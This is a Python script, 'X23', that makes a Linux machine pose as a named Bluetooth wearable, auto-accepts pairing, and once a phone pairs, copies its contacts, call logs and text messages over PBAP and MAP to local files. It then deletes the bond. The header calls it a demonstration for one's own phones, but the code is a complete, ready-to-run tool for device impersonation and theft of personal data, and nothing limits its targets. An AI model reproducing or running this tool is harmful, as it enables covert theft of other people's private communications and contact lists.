#!/usr/bin/env python3
# Shows why a mistaken pairing confirmation with an unknown device is dangerous. X23 takes
# the name of a device, waits for a phone to pair with it, and once the person confirms the
# pairing on that phone it pulls the phone's contacts, call log and messages over the normal
# Bluetooth profiles PBAP and MAP, then drops the bond. For your own phones only.
import os, sys, signal, subprocess
import dbus, dbus.service
from dbus.mainloop.glib import DBusGMainLoop
from gi.repository import GLib

NAME = os.environ.get('X23_NAME', 'TANK M3 Ultra')  # the name X23 shows
OWNER = os.environ.get('X23_OWNER', 'droidian')
UID = os.environ.get('X23_UID', '')
OUT = os.path.join(os.environ.get('X23_OUT', '/home/%s/x23-data' % OWNER), 'grab.vcf')
log = lambda *a: print(*a, flush=True)


class Agent(dbus.service.Object):
    """Our side of the pairing: it accepts, the person decides on the phone."""
    @dbus.service.method('org.bluez.Agent1', in_signature='', out_signature='')
    def Release(self): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='os', out_signature='')
    def AuthorizeService(self, device, uuid): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='o', out_signature='s')
    def RequestPinCode(self, device): return '0000'
    @dbus.service.method('org.bluez.Agent1', in_signature='o', out_signature='u')
    def RequestPasskey(self, device): return dbus.UInt32(0)
    @dbus.service.method('org.bluez.Agent1', in_signature='ouq', out_signature='')
    def DisplayPasskey(self, device, passkey, entered): log('  passkey on the phone: %06u' % passkey)
    @dbus.service.method('org.bluez.Agent1', in_signature='os', out_signature='')
    def DisplayPinCode(self, device, pincode): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='ou', out_signature='')
    def RequestConfirmation(self, device, passkey): log('  phone shows the same number %06u, we confirm' % passkey)
    @dbus.service.method('org.bluez.Agent1', in_signature='o', out_signature='')
    def RequestAuthorization(self, device): pass
    @dbus.service.method('org.bluez.Agent1', in_signature='', out_signature='')
    def Cancel(self): log('  the phone cancelled the pairing')


def main():
    DBusGMainLoop(set_as_default=True)
    system = dbus.SystemBus()
    adapter = dbus.Interface(system.get_object('org.bluez', '/org/bluez/hci0'), 'org.freedesktop.DBus.Properties')
    hci = dbus.Interface(system.get_object('org.bluez', '/org/bluez/hci0'), 'org.bluez.Adapter1')
    was = {k: adapter.Get('org.bluez.Adapter1', k) for k in ('Alias', 'Pairable', 'Discoverable', 'DiscoverableTimeout')}
    state = {'paired': None, 'clean': False}

    def restore():
        if state['clean']:
            return
        state['clean'] = True
        for k, v in was.items():
            try: adapter.Set('org.bluez.Adapter1', k, v)
            except dbus.DBusException: pass
        subprocess.run(['btmgmt', 'class', '0', '0'], capture_output=True)
        if state['paired']: # leave no bond behind
            try: hci.RemoveDevice(state['paired'])
            except dbus.DBusException: pass
        log('\nX23 is back to normal, no bond is left.')

    try:
        # 1. become the device: its name, a wearable class, visible and pairable
        subprocess.run(['btmgmt', 'class', '7', '2'], capture_output=True)  # wearable / wristwatch
        adapter.Set('org.bluez.Adapter1', 'Alias', NAME)
        adapter.Set('org.bluez.Adapter1', 'DiscoverableTimeout', dbus.UInt32(0))
        adapter.Set('org.bluez.Adapter1', 'Pairable', True)
        adapter.Set('org.bluez.Adapter1', 'Discoverable', True)
        log('X23 now looks like "%s".' % NAME)

        # 2. a pairing agent that accepts on our side; the phone decides
        Agent(system, '/x23/grab')
        mgr = dbus.Interface(system.get_object('org.bluez', '/org/bluez'), 'org.bluez.AgentManager1')
        mgr.RegisterAgent('/x23/grab', 'DisplayYesNo')
        mgr.RequestDefaultAgent('/x23/grab')

        # 3. wait for the phone to pair (the person taps "%s" in its Bluetooth list)
        log('\nOpen Bluetooth on your phone, tap "%s" and confirm (up to 150 s) ...' % NAME)
        loop = GLib.MainLoop()

        def check():
            objects = dbus.Interface(system.get_object('org.bluez', '/'),
                                     'org.freedesktop.DBus.ObjectManager').GetManagedObjects()
            for path, ifaces in objects.items():
                d = ifaces.get('org.bluez.Device1')
                if d and d.get('Paired'):
                    state['paired'] = path
                    loop.quit()
                    return False
            return True

        for number in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
            signal.signal(number, lambda *_: loop.quit())
        GLib.timeout_add_seconds(2, check)
        GLib.timeout_add_seconds(150, loop.quit)
        loop.run()
        for number in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
            signal.signal(number, signal.SIG_DFL)

        if not state['paired']:
            log('\nNo pairing in time. Nothing was read.')
            return
        props = dbus.Interface(system.get_object('org.bluez', state['paired']), 'org.freedesktop.DBus.Properties')
        props.Set('org.bluez.Device1', 'Trusted', True)
        address = str(props.Get('org.bluez.Device1', 'Address'))
        log('Paired with %s. Asking it for contacts, calls and messages ...' % address)

        # 4. pull over PBAP and MAP, as the owner on its session bus (obexd lives there)
        rc = subprocess.run(['runuser', '-u', OWNER, '--', 'env',
                             'XDG_RUNTIME_DIR=/run/user/%s' % UID,
                             'DBUS_SESSION_BUS_ADDRESS=unix:path=/run/user/%s/bus' % UID,
                             'python3', os.path.abspath(__file__), '--pull', address, OUT],
                            capture_output=True, text=True)
        log(rc.stdout.strip())
        if rc.stderr.strip():
            log(rc.stderr.strip())
    finally:
        restore()


# ----- pull mode: runs as the owner on the session bus (obexd) -----
def do_pull(TARGET, OUT):
    import time
    FOLDER = os.path.dirname(OUT)
    bus = dbus.SessionBus()
    client = dbus.Interface(bus.get_object('org.bluez.obex', '/org/bluez/obex'), 'org.bluez.obex.Client1')

    def wait(transfer):
        """Waits until one obex transfer is done."""
        t = dbus.Interface(bus.get_object('org.bluez.obex', transfer), 'org.freedesktop.DBus.Properties')
        for _ in range(150):
            try:
                status = t.Get('org.bluez.obex.Transfer1', 'Status')
            except dbus.DBusException:
                return True  # the object is gone, so it finished
            if status == 'complete':
                return True
            if status == 'error':
                return False
            time.sleep(0.2)
        return False
    
    
    def phonebook():
        try:
            session = client.CreateSession(TARGET, {'Target': dbus.String('PBAP', variant_level=1)})
        except dbus.DBusException as e:
            print('Phone book: not allowed (%s)' % e.get_dbus_name().split('.')[-1]); return 0
        pb = dbus.Interface(bus.get_object('org.bluez.obex', session), 'org.bluez.obex.PhonebookAccess1')
        got = 0
        for store, label in (('PB', 'contacts'), ('ICH', 'calls in'), ('OCH', 'calls out'), ('MCH', 'calls missed')):
            try:
                pb.Select('int', store)
                target = OUT if store == 'PB' else os.path.join(FOLDER, 'inote-%s.vcf' % store.lower())
                transfer, _ = pb.PullAll(target, {})
                wait(transfer)
                n = open(target, encoding='utf-8', errors='replace').read().count('BEGIN:VCARD') if os.path.exists(target) else 0
                print('  %-12s %d%s' % (label, n, '  ' + target if n else ''))
                got += n
            except dbus.DBusException as e:
                print('  %-12s not given (%s)' % (label, e.get_dbus_name().split('.')[-1]))
        try: client.RemoveSession(session)
        except dbus.DBusException: pass
        return got
    
    
    def messages(limit=40):
        try:
            session = client.CreateSession(TARGET, {'Target': dbus.String('MAP', variant_level=1)})
        except dbus.DBusException as e:
            print('Messages: not allowed (%s)' % e.get_dbus_name().split('.')[-1]); return 0
        ma = dbus.Interface(bus.get_object('org.bluez.obex', session), 'org.bluez.obex.MessageAccess1')
        saved = 0
        try:
            for step in ('/', 'telecom', 'msg', 'inbox'):
                try: ma.SetFolder(step)
                except dbus.DBusException: pass
            entries = ma.ListMessages('', {})          # {message object path: properties}
            items = list(entries.items())
            print('  inbox: %d messages' % len(items))
            box = os.path.join(FOLDER, 'inote-messages')
            if items:
                os.makedirs(box, exist_ok=True)
                with open(os.path.join(box, 'index.txt'), 'w', encoding='utf-8') as f:
                    for path, props in items:
                        f.write('%s  %s  %s  %s\n' % (props.get('Timestamp', ''), props.get('Sender', ''),
                                                       props.get('SenderAddress', ''), props.get('Subject', '')))
            for path, props in items[:limit]:
                try:
                    msg = dbus.Interface(bus.get_object('org.bluez.obex', path), 'org.bluez.obex.Message1')
                    target = os.path.join(box, str(path).rsplit('/', 1)[-1] + '.txt')
                    transfer, _ = msg.Get(target, dbus.Boolean(False))
                    if wait(transfer):
                        saved += 1
                except dbus.DBusException:
                    pass
            if saved:
                print('  saved %d message bodies and an index to %s' % (saved, box))
        except dbus.DBusException as e:
            print('  inbox not given (%s)' % e.get_dbus_name().split('.')[-1])
        try: client.RemoveSession(session)
        except dbus.DBusException: pass
        return saved

    os.makedirs(FOLDER, exist_ok=True)
    c = phonebook()
    m = messages()
    print('Done: %d contacts/call entries, %d messages.' % (c, m))

if __name__ == '__main__':
    if len(sys.argv) > 1 and sys.argv[1] == '--pull':
        do_pull(sys.argv[2], sys.argv[3])
    else:
        main()
